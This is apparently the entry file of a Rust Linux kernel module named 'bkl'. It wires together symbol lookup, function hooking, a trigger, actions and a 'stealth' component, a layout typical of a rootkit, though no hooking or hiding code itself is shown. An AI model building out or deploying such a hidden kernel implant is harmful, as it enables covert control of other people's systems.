#![allow(dead_code)]

#[path = "src/bindings_raw.rs"]
pub mod raw;

#[path = "src/kallsyms.rs"]
pub mod kallsyms;

#[path = "src/config.rs"]
pub mod config;

#[path = "src/compat.rs"]
pub mod compat;

#[path = "src/hook.rs"]
pub mod hook;

#[path = "src/state.rs"]
pub mod state;

#[path = "src/action/mod.rs"]
pub mod action;

#[path = "src/trigger/mod.rs"]
pub mod trigger;

#[path = "src/stealth/mod.rs"]
pub mod stealth;
 
use kernel::c_str;
use kernel::prelude::*;

#[cfg(not(rfl_new_api))]
module! {
    type: BKLmodule,
    name: "bkl",
    author: "burdi14",
    description: "_",
    license: "GPL",
}

#[cfg(rfl_new_api)]
module! {
    type: BKLmodule,
    name: "bkl",
    authors: ["burdi14"],
    description: "_",
    license: "GPL",
}

struct BKLmodule;

impl kernel::Module for BKLmodule {
    fn init(_module: &'static ThisModule) -> Result<Self> {
        pr_info!("init\n");

        kallsyms::init()?;
        hook::init()?;
        trigger::install()?;
        if let Err(e) = stealth::install() {
            trigger::remove();
            return Err(e);
        }
        // kallsyms::check()?;
        Ok(BKLmodule)
    }
}

impl Drop for BKLmodule {
    fn drop(&mut self) {
        trigger::remove();
        stealth::remove();
        pr_info!("exit\n");
    }
}
